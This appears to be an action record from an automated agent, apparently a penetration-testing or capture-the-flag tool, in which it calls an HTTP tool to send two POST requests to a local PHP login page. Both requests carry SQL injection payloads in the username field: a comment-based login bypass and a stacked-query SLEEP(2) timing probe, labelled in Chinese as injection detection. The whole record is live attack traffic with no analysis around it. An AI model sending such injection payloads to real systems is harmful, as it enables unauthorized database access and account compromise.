# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"stack_ctrl","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' -- -"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32938/index.php"},"reason":"堆叠探测对照（无延迟）","tool_name":"do_http_request"},{"identifier":"stack_sleep","params":{"form":{"password":"x12345678","submit":"submit","username":"admin'; SELECT SLEEP(2) -- -"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32938/index.php"},"reason":"堆叠注入探测 SLEEP(2)","tool_name":"do_http_request"}],"identifier":"probe_stacked_queries"}
```

